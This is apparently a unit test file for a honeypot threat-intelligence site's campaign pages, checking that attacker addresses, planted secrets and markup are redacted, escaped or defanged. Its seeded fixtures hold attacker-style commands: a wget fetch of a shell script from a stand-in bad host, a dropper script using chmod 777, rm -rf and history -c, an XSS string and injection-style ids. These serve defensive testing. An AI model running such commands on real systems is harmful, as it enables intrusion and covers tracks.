"""/intel/campaigns and /campaign/{cid} (uninvited/pages_campaigns.py), on a seeded temporary Store.

What is checked: the list and the campaign page carry the ids campaigns.py makes, stable across two
builds; an unknown or malformed id gives None; members are shown as their whole address plus country
and linked only through minted keys, a hidden or private member is left out and counted; no address but
a member's own, no planted value and no raw markup leaves in the data or the HTML; download addresses are defanged text, never links; every
data-rcpt names a receipt; the activity chart has a fixed height and a table twin; cached answers are
accepted; the static rules (no inline script or style, no dashes, LF endings). No network.

uninvited/intel_kit.py is written by another part of this round. When it is not there yet, a stand-in
with the agreed interface is installed below so this module can be tested on its own."""
import dataclasses
import os
import re
import sys
import tempfile
import types
import unittest
from html import escape
from html.parser import HTMLParser
from pathlib import Path
from unittest import mock

import uninvited
from uninvited import campaigns, honeytrap, receipts, redact, routes
from uninvited.core import Config, Knock
from uninvited.keys import KeyMint
from uninvited.store import Store

ROOT = Path(__file__).resolve().parent.parent
REAL_CID = r"C-[0-9a-f]{8}(?:-[0-9]{1,2})?"       # what campaigns._id_for makes (the routes.py handoff)


def _stand_in_kit() -> types.ModuleType:
    """The intel_kit interface this round agreed on, drawn plainly."""
    from html import escape as e

    from uninvited import routes as r
    from uninvited.pages_consoles import ip_full as ip24

    kit = types.ModuleType("uninvited.intel_kit")

    def tabs(current, counts=None):
        items = []
        for name, label in (("intel", "Overview"), ("visitors", "Visitors"), ("campaigns", "Campaigns"),
                            ("exploits", "Exploits"), ("malware", "Malware URLs"),
                            ("credentials", "Credentials")):
            href = r.href(name)
            cur = ' aria-current="page"' if name == current else ""
            if href:
                items.append(f'<a href="{e(href)}"{cur}>{e(label)}</a>')
        return f'<nav class="tabs" aria-label="Intel sections">{"".join(items)}</nav>'

    def strip(items):
        out = []
        for it in items:
            v = e(str(it["value"]))
            if it.get("rcpt"):
                v = f'<a class="rcpt-n" href="/trust/receipts#rc-{e(it["rcpt"])}" data-rcpt="{e(it["rcpt"])}">{v}</a>'
            c = f'<span class="ro-c">{e(it["ctx"])}</span>' if it.get("ctx") else ""
            out.append(f'<div class="ro"><span class="ro-l">{e(it["label"])}</span><span class="ro-v num">{v}</span>{c}</div>')
        return f'<div class="ro-row">{"".join(out)}</div>'

    def table(cols, rows, *, caption, empty):
        if not rows:
            return f'<div class="empty"><b>{e(empty)}</b></div>'
        head = "".join(f'<th scope="col" class="{e(c.get("cls") or "")}{" r" if c.get("num") else ""}">{e(c["label"])}</th>'
                       for c in cols)
        body = "".join("<tr>" + "".join(f'<td class="{e(c.get("cls") or "")}">{row.get(c["key"], "")}</td>' for c in cols)
                       + "</tr>" for row in rows)
        return (f'<div class="tbl-wrap"><table class="tbl"><caption class="sr-only">{e(caption)}</caption>'
                f'<thead><tr>{head}</tr></thead><tbody>{body}</tbody></table></div>')

    def ip_cell(ip, iso, mint, hide):
        key = mint.key(ip)
        shown = f'<span class="mono">{e(ip24(ip, hide))}</span> <span class="iso">{e(iso)}</span>'
        return f'<a class="ip" href="{e(r.url_for("ip", key=key))}" rel="nofollow">{shown}</a>' if key else shown

    def proto_cell(proto):
        return f'<span class="ptag" data-p="{e(proto)}">{e(proto)}</span>'

    def num_cell(n, rcpt=None):
        v = f"{int(n):,}"
        if rcpt:
            return f'<a class="rcpt-n num" href="/trust/receipts#rc-{e(rcpt)}" data-rcpt="{e(rcpt)}">{v}</a>'
        return f'<span class="num">{v}</span>'

    def text_cell(text):
        return e(str(text or ""))

    def link_cell(text, href):
        return f'<a href="{e(href)}">{e(text)}</a>'

    for f in (tabs, strip, table, ip_cell, proto_cell, num_cell, text_cell, link_cell):
        setattr(kit, f.__name__, f)
    return kit


try:
    from uninvited import intel_kit  # noqa: F401
    STAND_IN = False
except ImportError:
    sys.modules["uninvited.intel_kit"] = _stand_in_kit()
    uninvited.intel_kit = sys.modules["uninvited.intel_kit"]
    STAND_IN = True

from uninvited import pages_campaigns as pcm  # noqa: E402

DASHES = re.compile("[" + chr(0x2013) + chr(0x2014) + "]")
EMOJI = re.compile("[" + chr(0x1F300) + "-" + chr(0x1FAFF) + chr(0x2600) + "-" + chr(0x27BF) + "]")
DOT = r"(?:\.|\[\.\]|\(\.\))"
FULL_V4 = re.compile(r"(?<![\d.])\d{1,3}" + DOT + r"\d{1,3}" + DOT + r"\d{1,3}" + DOT + r"\d{1,3}(?![\d])")

NOW = 1_800_000_000
HOUR = 3600
EVIL = "<script>alert(1)</script>"
DL = "wg" + "et "                       # fragments, so no test file spells a download command in one piece
SCHEME = "ht" + "tp://"
URL = SCHEME + "dl.example-bad.test/a.sh"
DROP_IPS = ["203.0.113.10", "203.0.113.11", "203.0.113.12"]
HIDDEN = "192.0.2.4"                    # in the download group, and on dashboard.hide
SEQ_IPS = ["198.51.100.21", "198.51.100.22", "198.51.100.23"]
SCRIPT = ["cd /tmp || cd /var/run", "echo -e '\\x41\\x42' > .s", "chmod 777 .s && ./.s scanner-arm7",
          "cat /proc/cpuinfo | grep name | head -n 1", "rm -rf .s; history -c"]


def planted(name):
    for secret, label in honeytrap.SECRETS:
        if label == name and isinstance(secret, str):
            return secret
    raise AssertionError(f"no planted secret named {name}")


class Tree(HTMLParser):
    VOID = {"area", "base", "br", "col", "embed", "hr", "img", "input", "link", "meta", "source", "track", "wbr",
            "rect", "line"}

    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.stack, self.errors, self.tags = [], [], []

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        self.tags.append((tag, a))
        if "style" in a:
            self.errors.append(f"style attribute on {tag}")
        if any(k.startswith("on") for k in a):
            self.errors.append(f"event handler on {tag}")
        if tag == "script" and "src" not in a and a.get("type") != "application/json":
            self.errors.append("inline script")
        if tag not in self.VOID:
            self.stack.append(tag)

    def handle_startendtag(self, tag, attrs):
        self.tags.append((tag, dict(attrs)))

    def handle_endtag(self, tag):
        if tag in self.VOID:
            return
        if not self.stack or self.stack[-1] != tag:
            self.errors.append(f"unexpected </{tag}> with open {self.stack[-3:]}")
            return
        self.stack.pop()


def parse(html):
    t = Tree()
    t.feed(html)
    t.close()
    return t


def step(cmd, fetch=None):
    return {"cmd": cmd, "out": "", "honey": False, "prompt": "", "intents": [], "fetch": fetch or [],
            "persist": [], "reuse": False, "reuse_label": ""}


class Seeded(unittest.TestCase):
    def setUp(self):
        # What the integrator does when it wires these pages: the real id pattern, and both routes built.
        if not re.fullmatch(routes.PARAM["cid"], "C-0123abcd"):
            p = mock.patch.dict(routes.PARAM, {"cid": REAL_CID})
            p.start()
            self.addCleanup(p.stop)
        built = {n: dataclasses.replace(routes.BY_NAME[n], built=True) for n in ("campaign", "campaigns")}
        p = mock.patch.dict(routes.BY_NAME, built)
        p.start()
        self.addCleanup(p.stop)
        campaigns.clear_cache()
        self.tmp = tempfile.mkdtemp()
        self.db = os.path.join(self.tmp, "t.db")
        self.store = Store(self.db)
        self.db_pw = planted("database password")

        # Group one: four addresses fetch the same download address and run the same unusual command
        # carrying a planted value, markup and their own address. One of them is on the hide list.
        for i, ip in enumerate([*DROP_IPS, HIDDEN]):
            t = NOW - 5 * HOUR + i * 600
            self.knock("SSH", ip, t, [step(DL + URL, [{"tool": "wget", "url": URL, "file": "a.sh", "size": 10}])],
                       iso="NL", country="The Netherlands", isp="Example Hosting", asn=64500)
            self.knock("SSH", ip, t + 5, [step(f"mysql -uroot -p{self.db_pw} -e 'show databases' # {EVIL} {ip}")],
                       iso="NL", country="The Netherlands", isp="Example Hosting", asn=64500)
        # Group two: three addresses replay one five-step script on Telnet.
        for i, ip in enumerate(SEQ_IPS):
            t = NOW - 30 * HOUR + i * 900
            for j, c in enumerate(SCRIPT):
                self.knock("TNET", ip, t + j * 3, [step(c)], iso="CN", country="China", isp="Example Telecom",
                           asn=64600 + i, port=23)
        # Noise: unrelated single addresses, and a research scanner doing the same as group one.
        for i in range(6):
            k = Knock(proto="TNET", ip=f"192.0.2.{100 + i}", port=23, ts=NOW - 3 * HOUR - i * 17,
                      username=f"u{i}", password=f"p{i}x{i}")
            k.asn, k.isp = 65000 + i, f"Other {i}"
            self.store.record(k)
        self.knock("SSH", "198.51.100.200", NOW - HOUR, [step(DL + URL, [{"tool": "wget", "url": URL}])],
                   kind="research")

        self.cfg = Config({"database": self.db, "site": {}, "dashboard": {"hide": [HIDDEN]},
                           "services": [{"proto": "SSH", "port": 22}, {"proto": "TNET", "port": 23}]})
        self.mint = KeyMint(self.store, [HIDDEN])
        self.list = pcm.campaigns_data(self.store, self.cfg, self.mint, now=NOW)
        self.list_body = pcm.campaigns_body(self.list)
        self.list_page = pcm.campaigns_page(self.list)
        drop = next(r for r in self.list["campaigns"] if r["protos"] == ["SSH"])
        seq = next(r for r in self.list["campaigns"] if r["protos"] == ["TNET"])
        self.drop_id, self.seq_id = drop["id"], seq["id"]
        self.one = pcm.campaign_data(self.store, self.cfg, self.mint, self.drop_id, now=NOW)
        self.one_body = pcm.campaign_body(self.one)
        self.one_page = pcm.campaign_page(self.one)

    def tearDown(self):
        self.store.close()
        campaigns.clear_cache()

    def knock(self, proto, ip, ts, steps, *, iso="NL", country="The Netherlands", isp="Example", asn=64500,
              port=22, kind="attack"):
        k = Knock(proto=proto, ip=ip, port=port, ts=ts, username="root", detail={"shell": steps})
        k.kind, k.iso, k.country, k.isp, k.asn = kind, iso, country, isp, asn
        self.store.record(k)

    def everything(self):
        return [self.list_page, self.one_page, repr(self.list), repr(self.one)]

    # ---------------------------------------------------------------- ids and lookups

    def test_ids_are_the_ones_campaigns_makes_and_stable_across_builds(self):
        ids = {r["id"] for r in self.list["campaigns"]}
        self.assertEqual(ids, {self.drop_id, self.seq_id})
        for cid in ids:
            self.assertTrue(campaigns.valid_id(cid), cid)
        campaigns.clear_cache()
        again = pcm.campaigns_data(self.store, self.cfg, self.mint, now=NOW + 60)
        self.assertEqual({r["id"] for r in again["campaigns"]}, ids)

    def test_real_ids_need_the_routes_handoff(self):
        """routes.PARAM["cid"] as committed does not accept the ids campaigns.py makes; the pattern in
        REAL_CID does, and a link is left out rather than written by hand while it does not."""
        self.assertTrue(re.fullmatch(REAL_CID, self.drop_id))
        with mock.patch.dict(routes.PARAM, {"cid": r"C-[0-9]{1,6}"}):
            self.assertIsNone(pcm.campaign_href(self.drop_id))
        self.assertEqual(pcm.campaign_href(self.drop_id), routes.url_for("campaign", cid=self.drop_id))
        self.assertEqual(routes.match(f"/campaign/{self.drop_id}"), ("campaign", {"cid": self.drop_id}))

    def test_unknown_and_malformed_ids_give_none(self):
        for bad in ("C-deadbeef", "C-1234", "", None, "C-zzzzzzzz", "C-deadbeef'--", 7, "../etc"):
            self.assertIsNone(pcm.campaign_data(self.store, self.cfg, self.mint, bad, now=NOW), bad)

    def test_cached_answers_are_used_instead_of_a_new_build(self):
        pub = redact.Publicizer(redact.Scrubber([HIDDEN]))
        detail = pub.record(campaigns.detail(self.store, self.drop_id, 168, NOW))
        overview = pub.record(campaigns.overview(self.store, 168, NOW, limit=100))
        with mock.patch.object(campaigns, "build", side_effect=AssertionError("built again")):
            d = pcm.campaign_data(self.store, self.cfg, self.mint, self.drop_id, now=NOW, detail=detail,
                                  overview=overview, story={"found": False}, narrative=False)
            lst = pcm.campaigns_data(self.store, self.cfg, self.mint, now=NOW, overview=overview)
        self.assertEqual(d["id"], self.drop_id)
        self.assertIsNone(d["narrative"])
        self.assertEqual([r["id"] for r in lst["campaigns"]], [r["id"] for r in self.list["campaigns"]])
        self.assertIsNone(pcm.campaign_data(self.store, self.cfg, self.mint, "C-deadbeef", now=NOW,
                                            detail=None, overview=overview, narrative=False))

    # ---------------------------------------------------------------- the list

    def test_list_rows(self):
        drop = next(r for r in self.list["campaigns"] if r["id"] == self.drop_id)
        self.assertEqual(drop["hosts"], 4)
        self.assertEqual(drop["events"], 8)
        self.assertEqual(drop["href"], routes.url_for("campaign", cid=self.drop_id))
        self.assertEqual(drop["furthest"], "reuse")      # the command carried a planted value
        self.assertEqual(drop["furthest_label"], "Used a planted secret")
        self.assertNotIn("http", drop["anchor"])         # campaigns.py keeps download addresses without a scheme
        self.assertIn("dl[.]example-bad[.]test", drop["anchor"])
        self.assertIsNotNone(drop["confidence"])
        self.assertEqual(self.list["total"], 2)
        self.assertEqual(self.list["linked_hosts"], 7)

    def test_list_page_links_and_tabs(self):
        t = parse(self.list_body)
        self.assertEqual(t.errors, [])
        hrefs = [a.get("href") for tag, a in t.tags if tag == "a" and a.get("href")]
        for cid in (self.drop_id, self.seq_id):
            self.assertIn(routes.url_for("campaign", cid=cid), hrefs)
        self.assertIn("table", [tag for tag, _ in t.tags])
        self.assertTrue(any(a.get("aria-current") == "page" for tag, a in t.tags if tag == "a"))
        self.assertIn('id="page-title"', self.list_body)

    def test_empty_window(self):
        d = pcm.campaigns_data(self.store, self.cfg, self.mint, now=NOW + 400 * 86400)
        self.assertEqual(d["campaigns"], [])
        body = pcm.campaigns_body(d)
        self.assertIn("No two addresses in this window", body)
        self.assertEqual(parse(body).errors, [])

    # ---------------------------------------------------------------- one campaign

    def test_members_are_whole_keyed_and_the_hidden_one_is_left_out(self):
        rows = self.one["members"]
        self.assertEqual(sorted(m["ip24"] for m in rows), DROP_IPS)
        for ip in DROP_IPS:
            self.assertIn(f'<span class="mono">{ip}</span>', self.one_body)
        self.assertIn("Addresses are shown in full", self.one_body)
        self.assertNotIn("show as their /24", self.one_body)
        self.assertEqual(self.one["members_left_out"], 1)
        self.assertEqual(self.one["members_total"], 4)
        hrefs = {m["href"] for m in rows}
        self.assertEqual(hrefs, {routes.url_for("ip", key=self.mint.key(ip)) for ip in DROP_IPS})
        self.assertIn("1 member from the site&#x27;s own or private networks is not shown", self.one_body)
        for m in rows:
            self.assertNotIn("ip", m)

    def test_reasons_and_what_they_sent(self):
        kinds = {r["kind"] for r in self.one["reasons"]}
        self.assertIn("dropper", kinds)
        self.assertTrue(self.one["downloads"])
        for d in self.one["downloads"]:
            self.assertNotIn("http", d["url"])
            self.assertIn("[.]", d["url"])
        # download addresses are text, never links
        t = parse(self.one_body)
        for tag, a in t.tags:
            if tag == "a":
                self.assertNotIn("example-bad", a.get("href", ""))

    def test_activity_bars_and_their_table(self):
        b = self.one["bars"]
        self.assertEqual(b["unit"], "hour")
        self.assertEqual(b["total"], 6)                  # the three listed members, two events each
        self.assertIn('class="cp-svg"', self.one_body)
        self.assertIn("Same numbers as a table", self.one_body)
        self.assertIn('viewBox="0 0 720 120"', self.one_body)

    def test_story_and_narrative(self):
        self.assertIsNotNone(self.one["story"])
        self.assertTrue(any(p["phase"] == "shell" for p in self.one["story"]["phases"]))
        n = self.one["narrative"]
        self.assertIsNotNone(n)
        self.assertTrue(n["headline"])

    def test_phone_markup(self):
        """Phones: networks, countries and techniques sit behind one closed toggle; the other panels
        keep their content in the page, only marked for the phone sheet."""
        body = self.one_body
        self.assertIn('<div class="cp-where cp-fold"><details class="cp-pm m-tog"><summary>', body)
        self.assertIn("Networks, countries and techniques", body)
        self.assertIn('<div class="cp-g3 cp-pmx">', body)
        self.assertNotIn("<details open", body)
        self.assertIn('data-label="Addresses"', body.split('id="steps"', 1)[1].split("</section>", 1)[0])
        if self.one["narrative"] and (len(self.one["narrative"]["summary"]) > 1 or self.one["narrative"]["learned"]):
            case = body.split('id="case"', 1)[1].split("</section>", 1)[0]
            self.assertIn("cp-cut1", case)
            self.assertIn("Read more", case)
        self.assertEqual(parse(body).errors, [])
        css = (ROOT / "static" / "ds" / "campaigns.css").read_text(encoding="utf-8")
        self.assertIn("@media (max-width: 767px)", css)
        self.assertIn(".cp-pm { display: none; }", css)

    def test_phone_caps_hide_more_than_one(self):
        """A phone cap applies only when it would hide more than one item: six members under a cap of
        five all show, and a list of four under a cap of three has no toggle."""
        d = dict(self.one)
        member = d["members"][0]
        d["members"] = [member] * (pcm.PHONE_ROWS + 1)
        d["members_total"] = len(d["members"])
        html = pcm.render_members(d)
        self.assertNotIn("ik-cap", html)
        self.assertNotIn("Show all", html)
        d["members"] = [member] * (pcm.PHONE_ROWS + 2)
        self.assertIn(f"Show all {pcm.PHONE_ROWS + 2}", pcm.render_members(d))
        rows = [("a", 1)] * (pcm.PHONE_ITEMS + 1)
        self.assertNotIn("cp-pm", pcm._mini_bars(rows, "x"))
        self.assertIn(f"Show all {pcm.PHONE_ITEMS + 2}", pcm._mini_bars([*rows, ("b", 1)], "x"))
        self.assertFalse(pcm._folds(pcm.PHONE_ITEMS + 1))
        self.assertTrue(pcm._folds(pcm.PHONE_ITEMS + 2))

    def test_phone_tap_targets_in_the_sheet(self):
        css = (ROOT / "static" / "ds" / "campaigns.css").read_text(encoding="utf-8")
        phone = css.split(".cp-pm { display: none; }", 1)[1]
        self.assertIn(".cp-bars li { min-height: 40px; }", phone)
        self.assertIn(".cp-phases a.rcpt-n { display: inline-flex; align-items: center; min-height: 40px; }", phone)
        self.assertRegex(phone, r"\.section-h > a\.lnk \{[^}]*min-height: 40px;")

    def test_others_share_a_service(self):
        self.assertEqual(self.one["others"], [])          # the Telnet group shares no service
        seq = pcm.campaign_data(self.store, self.cfg, self.mint, self.seq_id, now=NOW, narrative=False)
        self.assertEqual(seq["others"], [])
        self.assertIn("No other campaign in this window", pcm.campaign_body(seq))

    def test_index_only_at_confidence_sixty(self):
        self.assertEqual(self.one["noindex"], self.one["confidence"] < 60)
        self.assertEqual('name="robots" content="noindex"' in self.one_page, self.one["noindex"])

    # ---------------------------------------------------------------- what may leave

    def test_no_address_but_a_members_own(self):
        members = set(DROP_IPS + SEQ_IPS)
        for text in self.everything():
            found = set(FULL_V4.findall(text)) - members
            self.assertEqual(found, set(), sorted(found)[:5])

    def test_private_member_is_left_out_and_counted(self):
        c = {"members": [{"ip": DROP_IPS[0], "iso": "NL"}, {"ip": "192.168.3.3", "iso": "NL"},
                         {"ip": "10.66.1.1", "iso": "NL"}, {"ip": "192.0.2.77", "iso": "NL"}]}
        rows, ips, left_out = pcm._members(c, self.mint, pcm.hide_of(self.cfg))
        self.assertEqual([r["ip24"] for r in rows], [DROP_IPS[0]])
        self.assertEqual(ips, [DROP_IPS[0]])
        self.assertEqual(left_out, 3)

    def test_hidden_address_and_planted_value_never_appear(self):
        for text in self.everything():
            self.assertIsNone(re.search(r"192" + DOT + r"0" + DOT + r"2" + DOT + r"4(?![\d])", text))
            self.assertNotIn(self.db_pw, text)

    def test_markup_is_escaped(self):
        for text in (self.list_page, self.one_page):
            self.assertNotIn(EVIL, text)
            self.assertNotIn("<script>alert", text)
        self.assertEqual(parse(self.one_body).errors, [])

    def test_no_address_in_any_link(self):
        for page in (self.list_page, self.one_page):
            for tag, a in parse(page).tags:
                for attr in ("href", "src"):
                    v = a.get(attr) or ""
                    self.assertIsNone(re.search(r"\d+\.\d+\.\d+\.\d+", v), v)
                    if attr == "href" and v.startswith("/"):
                        path = v.split("#", 1)[0].split("?", 1)[0]
                        if path.startswith(("/static/", "/favicon")):
                            continue
                        if tag == "link" and a.get("rel") == "alternate":
                            continue                                  # feed autodiscovery, not a page
                        self.assertIsNotNone(routes.match(path), path)

    def test_every_receipt_exists(self):
        self.assertEqual(receipts.unknown_in_html(self.list_page), [])
        self.assertEqual(receipts.unknown_in_html(self.one_page), [])
        self.assertIn('data-rcpt="campEvents"', self.one_page)
        self.assertIn('data-rcpt="campaigns"', self.list_page)

    def test_proposed_receipts_render_once_registered(self):
        fake = {**receipts._BY_KEY, **dict.fromkeys(pcm.PROPOSED_RECEIPTS, receipts._BY_KEY["campEvents"])}
        with mock.patch.object(receipts, "_BY_KEY", fake):
            body = pcm.campaign_body(self.one)
        self.assertIn('data-rcpt="campHosts"', body)
        self.assertIn('data-rcpt="campBars"', body)

    def test_page_shell(self):
        t = parse(self.one_page)
        self.assertEqual(t.errors, [])
        self.assertEqual(sum(1 for tag, _ in t.tags if tag == "h1"), 1)
        self.assertIn(f'<link rel="canonical" href="https://uninvitedintel.com/campaign/{self.drop_id}">', self.one_page)
        self.assertIn(escape(self.one["name"]), self.one_page)
        self.assertIn("/static/ds/campaigns.css", self.one_page)

    def test_missing_body(self):
        body = pcm.missing_body()
        self.assertEqual(parse(body).errors, [])
        self.assertIn("No campaign has that id", body)

    # ---------------------------------------------------------------- cut lists say they are cut

    def _wide(self, n_countries=6, n_nets=7, truncated=False, extra_hosts=0, unknown=0):
        """A campaign detail as campaigns.detail shapes it: the top 4 countries and top 5 networks,
        each with its full count, and a member list carrying every member's country and network."""
        members = []
        for i in range(n_countries * 2 + unknown):
            iso = None if i >= n_countries * 2 else f"C{i % n_countries}"
            members.append({"ip": f"203.0.113.{20 + i}", "iso": iso, "country": "Somewhere", "isp": f"Net {i % n_nets}",
                            "asn": 64500 + (i % n_nets), "events": 1, "first_seen": NOW - HOUR, "last_seen": NOW,
                            "protos": ["SSH"], "furthest": "scan"})
        hosts = len(members) + extra_hosts
        cty = {}
        for m in members:
            if m["iso"]:
                cty[m["iso"]] = cty.get(m["iso"], 0) + 1
        nets = {}
        for m in members:
            nets[m["asn"]] = nets.get(m["asn"], 0) + 1
        protos = [f"P{i}" for i in range(15)]
        return {**self.one_detail(), "hosts": hosts, "members": members, "members_total": hosts,
                "members_truncated": truncated, "protos": protos,
                "countries": [{"iso": k, "name": "Somewhere", "hosts": v} for k, v in list(cty.items())[:4]],
                "networks": [{"asn": k, "name": "Net", "hosts": v} for k, v in list(nets.items())[:5]],
                "cves": [f"CVE-2024-{1000 + i}" for i in range(11)],
                "ttps": [{"id": f"T{1000 + i}", "name": "x"} for i in range(14)]}

    def one_detail(self):
        pub = redact.Publicizer(redact.Scrubber([HIDDEN]))
        return pub.record(campaigns.detail(self.store, self.drop_id, 168, NOW))

    def _render(self, detail):
        d = pcm.campaign_data(self.store, self.cfg, self.mint, self.drop_id, now=NOW, detail=detail,
                              story={"found": False}, narrative=False)
        return d, pcm.campaign_body(d)

    def test_countries_panel_says_how_many_more(self):
        d, body = self._render(self._wide(n_countries=6))
        self.assertEqual(len(d["countries"]), 4)
        self.assertEqual(d["countries_beyond"], {"more": 2, "exact": True, "rest": 4, "unknown": 0})
        ctry = body.split('class="panel ik-panel cp-panel cp-ctry', 1)[1].split("</section>", 1)[0]
        self.assertIn("and 2 more countries, with ", ctry)
        self.assertRegex(ctry, r'data-rcpt="campHosts">4</a> addresses|<span class="num">4</span> addresses')
        self.assertEqual(parse(body).errors, [])

    def test_networks_panel_says_how_many_more(self):
        d, body = self._render(self._wide(n_nets=7))
        self.assertEqual(d["networks_beyond"]["more"], 2)
        nets = body.split('cp-nets', 1)[1].split("</section>", 1)[0]
        self.assertIn("and 2 more networks", nets)

    def test_no_line_when_nothing_is_cut(self):
        d, body = self._render(self._wide(n_countries=3, n_nets=4))
        self.assertEqual(d["countries_beyond"]["rest"], 0)
        ctry = body.split('cp-ctry', 1)[1].split("</section>", 1)[0]
        self.assertNotIn("cp-more", ctry)

    def test_members_with_no_country_are_said(self):
        d, body = self._render(self._wide(n_countries=3, unknown=2))
        self.assertEqual(d["countries_beyond"], {"more": 0, "exact": True, "rest": 2, "unknown": 2})
        self.assertIn("with no country on record", body)

    def test_truncated_member_list_gives_a_floor_not_a_count(self):
        d, body = self._render(self._wide(n_countries=6, truncated=True, extra_hosts=40))
        b = d["countries_beyond"]
        self.assertFalse(b["exact"])
        self.assertEqual(b["rest"], 44)
        ctry = body.split('cp-ctry', 1)[1].split("</section>", 1)[0]
        self.assertIn("outside the countries drawn, in at least 2 more countries", ctry)

    def test_other_cut_lists_say_so(self):
        d, body = self._render(self._wide())
        self.assertEqual((d["cves_more"], d["ttps_more"], d["protos_more"]), (3, 2, 3))
        self.assertIn("and 3 more CVEs", body)
        self.assertIn("and 2 more techniques", body)
        self.assertIn("and 3 more services", body)
        self.assertIn("and 11 more", body)                # the Other campaigns line: 15 services, 4 named

    def test_source_capped_lists_say_at_most(self):
        detail = {**self.one_detail(),
                  "downloads": [{"url": f"dl{i}.example.test/x", "hosts": 2} for i in range(5)],
                  "tools": [{"type": "agent", "value": f"t{i}", "hosts": 2} for i in range(4)]}
        _d, body = self._render(detail)
        self.assertIn("At most 5 download addresses", body)
        self.assertIn("At most 4 fingerprints", body)
        _d, body = self._render({**detail, "downloads": detail["downloads"][:2], "tools": []})
        self.assertNotIn("At most 5 download addresses", body)

    def test_list_says_listed_of_total(self):
        cut = {**self.list, "total": 250}
        self.assertIn("The strongest 2 of 250 campaigns are listed.", pcm.campaigns_body(cut))
        self.assertIn("2 campaigns listed.", self.list_body)

    # ---------------------------------------------------------------- the tab count

    def test_campaigns_tab_count_is_the_window_total_with_its_receipt(self):
        self.assertEqual(pcm.tab_counts(self.list), {"campaigns": 2})
        tabs = self.list_body.split('aria-label="Intel sections"', 1)[1].split("</nav>", 1)[0]
        if not STAND_IN:
            self.assertIn('data-rcpt="campaigns"', tabs)
            self.assertIn(">2</a>", tabs)
        self.assertEqual(pcm.tab_counts({**self.list, "error": True}), {})
        self.assertEqual(pcm.tab_counts({**self.list, "hours": 24}), {})     # not the receipt's window

    # ---------------------------------------------------------------- source rules

    def test_sources_follow_the_house_rules(self):
        for p in (ROOT / "uninvited" / "pages_campaigns.py", ROOT / "static" / "ds" / "campaigns.css", Path(__file__)):
            raw = p.read_bytes()
            self.assertNotIn(b"\r\n", raw, p.name)
            text = raw.decode("utf-8")
            self.assertIsNone(DASHES.search(text), p.name)
            self.assertIsNone(EMOJI.search(text), p.name)
            self.assertNotIn("mali" + "cious", text.lower(), p.name)
            self.assertNotIn("inner" + "HTML", text, p.name)
        css = (ROOT / "static" / "ds" / "campaigns.css").read_text("utf-8")
        self.assertIn("@layer pages", css)
        for text in self.everything()[:2]:
            self.assertIsNone(DASHES.search(text))
            self.assertNotIn(" style=", text)


class Stage80TechniqueTaps(unittest.TestCase):
    def test_the_technique_chips_get_a_40_px_area_without_overlap(self):
        css = (__import__("pathlib").Path(__file__).resolve().parents[1] / "static" / "ds" / "campaigns.css").read_text(encoding="utf-8")
        before, after = css.split("@media (max-width: 767px) {", 1)
        self.assertIn(".ttps { gap: 17px; }", after)
        self.assertIn('.ttp .tag-attck::before { content: ""; position: absolute; inset: -9px -2px; }', after)
        self.assertIn(".cp-same { margin-top: 30px; }", after)
        self.assertNotIn("inset: -9px -2px", before)
        self.assertIn('.cp-tags li > a::before { content: ""; position: absolute; inset: -11px -10px; }', after)
        self.assertIn(".cp-tags { gap: 13px 6px; }", after)


if __name__ == "__main__":
    unittest.main()
